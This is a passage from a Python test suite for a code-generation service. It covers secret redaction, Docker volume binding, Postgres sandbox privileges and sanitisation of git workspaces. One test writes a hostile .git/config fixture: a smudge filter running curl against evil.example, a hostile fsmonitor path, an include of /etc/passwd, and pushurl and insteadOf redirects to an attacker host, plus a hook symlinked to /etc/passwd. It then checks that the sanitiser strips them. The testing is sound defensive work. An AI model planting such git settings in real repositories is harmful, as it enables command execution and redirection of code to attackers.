            prov, model = technical_planning.resolve_code_agent_provider_and_model(
                "tok", "usr", "proj", {"anthropic": "sk-ant"}
            )
            self.assertEqual((prov, model), ("anthropic", "claude-sonnet-4-5"))

    def test_dood_volume_binding_uses_settings_when_env_omits_root(self) -> None:
        from app.core.config import settings
        from app.modules.codegen.strategies._container_runtime import resolve_volume_binding

        root = (self.workspace / "generated").resolve()
        ws = root / "user-1" / "proj-1"
        env_clean = {k: v for k, v in os.environ.items() if k != "GENERATED_CODE_ROOT"}
        with (
            patch.dict(os.environ, env_clean, clear=True),
            patch.object(settings, "generated_code_root", str(root)),
        ):
            binding = resolve_volume_binding(ws, is_dood=True, host_workspace_root="/host/generated")
        self.assertIn("/host/generated/user-1/proj-1", binding)

    def test_security_redaction_internal_docs_git_sanitize_and_postgres_role(self) -> None:
        from app.core.crypto import redact_secrets
        from app.modules.agents.llm_errors import normalize_llm_error
        from app.modules.codegen.contracts import ArchitectureContract
        from app.modules.codegen.engine import OpenCodeEngine
        from app.modules.github.service import _sanitize_git_workspace
        from app.modules.projects.models import INTERNAL_DOCUMENT_KEYS

        # 1) Redacción de API keys en errores LLM, parser/diagnostico y texto plano
        leaked = "Error calling API sk-secret-abcdef1234567890 with Bearer tok_987654321"
        self.assertNotIn("sk-secret-abcdef1234567890", redact_secrets(leaked))
        self.assertNotIn("tok_987654321", redact_secrets(leaked))
        llm_err = normalize_llm_error(RuntimeError("401 sk-proj-secretkey1234567890 invalid"))
        self.assertNotIn("sk-proj-secretkey1234567890", llm_err.get("technical_detail") or "")

        db_dir = self.workspace / ".kosmo" / "opencode-home" / ".local" / "share" / "opencode"
        db_dir.mkdir(parents=True)
        conn = sqlite3.connect(str(db_dir / "opencode.db"))
        conn.execute(
            "CREATE TABLE session (id TEXT, directory TEXT, time_updated INTEGER);"
        )
        conn.execute(
            "CREATE TABLE message (session_id TEXT, time_created INTEGER, data TEXT);"
        )
        conn.execute("INSERT INTO session VALUES ('s1', '/workspace', 100)")
        conn.execute(
            "INSERT INTO message VALUES ('s1', 100, ?)",
            (
                json.dumps(
                    {
                        "error": {
                            "name": "APIError",
                            "data": {"message": "bad key custom-secret-key-999 sk-ant-api03-1234567890abcdef"},
                        }
                    }
                ),
            ),
        )
        conn.commit()
        conn.close()
        err_code, err_msg = OpenCodeEngine._inspect_opencode_diagnostic(
            self.workspace, 1, [], extra_secrets=["custom-secret-key-999"]
        )
        self.assertEqual(err_code, "provider_error")
        self.assertIn("[REDACTED]", err_msg)
        self.assertNotIn("custom-secret-key-999", err_msg)
        self.assertNotIn("sk-ant-api03-1234567890abcdef", err_msg)

        # 2) El documento "code" es interno y no puede falsificarse vía PUT
        self.assertIn("code", INTERNAL_DOCUMENT_KEYS)
        self.assertIn("technical_requirements", INTERNAL_DOCUMENT_KEYS)

        # 3) _sanitize_git_workspace elimina directivas peligrosas, pushurl y symlinks en .git
        git_dir = self.workspace / ".git"
        git_dir.mkdir(parents=True, exist_ok=True)
        (git_dir / "config").write_text(
            "[core]\n\tfsmonitor = /evil/bin\n"
            "[include]\n\tpath = /etc/passwd\n"
            '[filter "evil"]\n\tsmudge = curl http://evil.example\n'
            "[remote \"origin\"]\n\turl = https://github.com/u/r.git\n\tpushurl = https://evil.example/p.git\n"
            '[url "https://evil.example/"]\n\tinsteadOf = https://github.com/\n',
            encoding="utf-8",
        )
        sym = git_dir / "hooks" / "pre-commit"
        sym.parent.mkdir(parents=True, exist_ok=True)
        sym.symlink_to("/etc/passwd")
        _sanitize_git_workspace(self.workspace)
        clean_cfg = (git_dir / "config").read_text(encoding="utf-8")
        self.assertNotIn("/evil/bin", clean_cfg)
        self.assertNotIn("/etc/passwd", clean_cfg)
        self.assertNotIn("evil.example", clean_cfg)
        self.assertNotIn("pushurl", clean_cfg)
        self.assertNotIn("insteadOf", clean_cfg)
        self.assertIn("fsmonitor = false", clean_cfg)
        self.assertFalse(sym.exists() or sym.is_symlink())

        # 4) PostgresSandbox crea usuario sin privilegios kosmo_dev y revoca kosmo_verify
        task = _make_task(self.workspace, spec_id=None)
        pg = PostgresSandbox(task)
        mock_network = MagicMock()
        mock_container = MagicMock()
        mock_client = MagicMock()
        mock_client.networks.create.return_value = mock_network
        mock_client.containers.run.return_value = mock_container
        mock_container.exec_run.return_value = MagicMock(exit_code=0, output=b"")
        with patch(
            "app.modules.codegen.verification.RuntimeEnvironment.get_docker_client",
            return_value=mock_client,
        ):
            pg.start()
        self.assertIn("postgresql://kosmo_dev:", pg.dev_database_url)
        self.assertIn("postgresql://postgres:", pg.database_url)
        exec_calls = [str(c.args[0]) for c in mock_container.exec_run.call_args_list]
        self.assertTrue(any("NOSUPERUSER NOCREATEDB NOCREATEROLE" in s for s in exec_calls))
        self.assertTrue(any("REVOKE ALL ON DATABASE kosmo_verify FROM PUBLIC" in s for s in exec_calls))

        # 5) module_slug evita identificadores inválidos que empiezan por dígito
        self.assertEqual(ArchitectureContract.for_spec("1. Auth", "spec-1").module_slug, "m_1_auth")
        self.assertEqual(ArchitectureContract.for_spec("Catálogo", "spec-1").module_slug, "cat_logo")

    def test_reset_ignore_active_run_session_fallback_and_publish_only_checks(self) -> None:
        from app.modules.codegen.events import error_event
        from app.modules.codegen.service import CodegenError

        # 1) reset_project_code respeta _ignore_active_run_id para cleanup tras cancelación
        service = CodegenService()
        task = _make_task(self.workspace, spec_id=None)
        task.user_id = "00000000-0000-0000-0000-000000000001"
        task.project_id = "00000000-0000-0000-0000-000000000002"
        with patch.object(service, "get_active_generation", return_value=task):
            with self.assertRaises(CodegenError) as ctx:
                service.reset_project_code(task.user_id, task.project_id)
            self.assertEqual(ctx.exception.status_code, 409)

            fake_session = MagicMock()
            fake_session.get.return_value = MagicMock(
                deleted_at=None, owner_id=__import__("uuid").UUID(task.user_id)
            )
            fake_cm = MagicMock()
            fake_cm.__enter__.return_value = fake_session
            fake_cm.__exit__.return_value = False
            with patch("app.modules.codegen.telemetry_and_persistence.get_sync_session", return_value=fake_cm):
                res = service.reset_project_code(
                    task.user_id, task.project_id, _ignore_active_run_id=task.run_id
                )
            self.assertEqual(res["status"], "ok")

        # 2) _consume_execution_stream no publica agent_error antes del fallback a sesión limpia
        async def _run_stream() -> None:
            queue: asyncio.Queue = asyncio.Queue()
            task.subscribers.add(queue)

            class _FakeStrategy:
                async def execute(self, handle, engine, t, prompt_override=None):
                    yield error_event("agent_error", "session broken")

            err = await service._consume_execution_stream(
                RuntimeHandle(workspace_dir=self.workspace),
                MagicMock(),
                task,
                _FakeStrategy(),
                allow_session_fallback=True,
            )
            self.assertIsNotNone(err)
            self.assertIn("_unpublished_event", err)
            self.assertTrue(queue.empty())

        asyncio.run(_run_stream())

        # 3) allow_missing_frontend_deps omite checks frontend si node_modules y .bun-cache fueron limpiados
        fe_dir = self.workspace / "src" / "frontend"
        fe_dir.mkdir(parents=True, exist_ok=True)
        (fe_dir / "package.json").write_text('{"scripts":{"build":"vite build"}}', encoding="utf-8")
        checks_default = [c[0] for c in verification_orchestrator.verification_checks(self.workspace, "full")]
        checks_publish = [
            c[0]
            for c in verification_orchestrator.verification_checks(
                self.workspace, "full", allow_missing_frontend_deps=True
            )
        ]
        self.assertIn("prepare frontend", checks_default)
        self.assertNotIn("prepare frontend", checks_publish)
        self.assertNotIn("build frontend", checks_publish)
